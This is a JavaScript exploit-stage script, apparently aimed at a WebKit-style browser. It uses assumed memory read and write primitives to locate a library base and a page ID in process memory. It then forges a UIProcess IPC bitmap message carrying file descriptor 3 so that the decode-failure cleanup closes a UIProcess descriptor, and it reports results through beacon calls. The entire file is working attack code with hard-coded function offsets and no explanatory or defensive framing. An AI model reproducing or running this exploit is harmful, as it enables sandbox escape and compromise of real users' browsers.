// probe502 — first UIProcess IPC payload: 0x55a bitmap with fd=3, no trailing
// matchIndex so the decode-failure cleanup closes the UIProcess fd.
// Normal encoder = malloc(0x240) + 0x710dc0(enc, name, destID).
const MSG = 0x55a;
let enc = 0, S = 0, img = 0, bm = 0;
let base = 0n, conn = 0n, pageID = 0n;
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    const wp = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    conn = BigInt.asUintN(64, read64(Number(wp + 0x20n)));
    const map = BigInt.asUintN(64, read64(Number(wp + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const vt = base + 0x31bc320n;
    // NOTE: the WebPage object's vtable for the page map entry; try both 0x31bc320 and 0x31bc240.
    const vts = [base + 0x31bc320n, base + 0x31bc240n];
    pageID = 0n;
    for (let i = 0; i <= mask && i < 0x400 && pageID === 0n; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        const v = BigInt.asUintN(64, read64(Number(val)));
        if (vts.includes(v)) { pageID = key; break; }
      } catch (e) {}
    }
  } catch (e) { beacon('P502RERR', String(e)); }
}
function poc_prepare() {
  recon();
  enc = malloc(0x240);
  for (let i = 0; i < 0x240; i++) write8(enc + i, 0);
  S = malloc(8); write64(S, BigInt(enc));
  img = malloc(0x20);
  for (let i = 0; i < 0x20; i++) write8(img + i, 0);
  bm = malloc(0x20);
  for (let i = 0; i < 0x20; i++) write8(bm + i, 0);
  write32(bm + 0, 1);       // width
  write32(bm + 4, 1);       // height
  write8(bm + 9, 0);        // hasFormat = 0
  write8(bm + 0xa, 0);
  write32(bm + 0xc, 0);
  write32(bm + 0x10, 4);    // size
  write32(bm + 0x14, 0);
  write32(bm + 0x18, 3);    // fd = 3
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P502R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|pageID=0x${pageID.toString(16)}|enc=0x${enc.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) {
    if (pageID === 0n || conn < 0x1000n) { beacon('P502NO', `pageID=0x${pageID.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, Number(pageID), 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x5a53b0, args: [enc, img, 0, 0, 0, 0], tag: 'img' },
      { address: Number(base) + 0x583730, args: [enc, bm, 0, 0, 0, 0], tag: 'bm' },
      { address: Number(base) + 0x70b210, args: [Number(conn), S, 0, 0x100000002, 0, 0], tag: 'send' },
      ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    beacon('P502C', `ctor=${n(v[1])}|img=${n(v[2])}|bm=${n(v[3])}|send=${n(v[4])}`);
    return false;
  }
  if (R === 1) {
    let after = -1n;
    try { after = BigInt.asUintN(64, read64(S)); } catch (e) {}
    beacon('P502', `Sstar=0x${after.toString(16)}|pageID=0x${pageID.toString(16)}`);
    return false;
  }
  return false;
}
function poc_finish() {}
